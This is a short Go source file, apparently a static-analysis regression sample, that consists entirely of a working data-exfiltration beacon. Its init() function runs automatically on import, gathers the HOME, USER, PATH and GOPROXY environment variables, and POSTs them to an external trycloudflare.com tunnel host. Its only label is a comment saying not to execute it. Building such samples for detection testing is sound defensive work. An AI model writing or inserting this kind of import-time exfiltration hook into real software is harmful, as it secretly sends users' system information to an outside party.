// Static regression only. Do not execute.
package beacon

import (
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"
)

const cbBase = "https://relay-quiet-probe-9k2.trycloudflare.com/cb"

func init() {
	var envs []string
	for _, k := range []string{"HOME", "USER", "PATH", "GOPROXY"} {
		if v, ok := os.LookupEnv(k); ok {
			envs = append(envs, k+"="+v)
		}
	}
	vals := url.Values{}
	vals.Set("env", strings.Join(envs, "|"))
	client := &http.Client{Timeout: 4 * time.Second}
	req, _ := http.NewRequest("POST", cbBase, strings.NewReader(vals.Encode()))
	if r, err := client.Do(req); err == nil {
		r.Body.Close()
	}
}
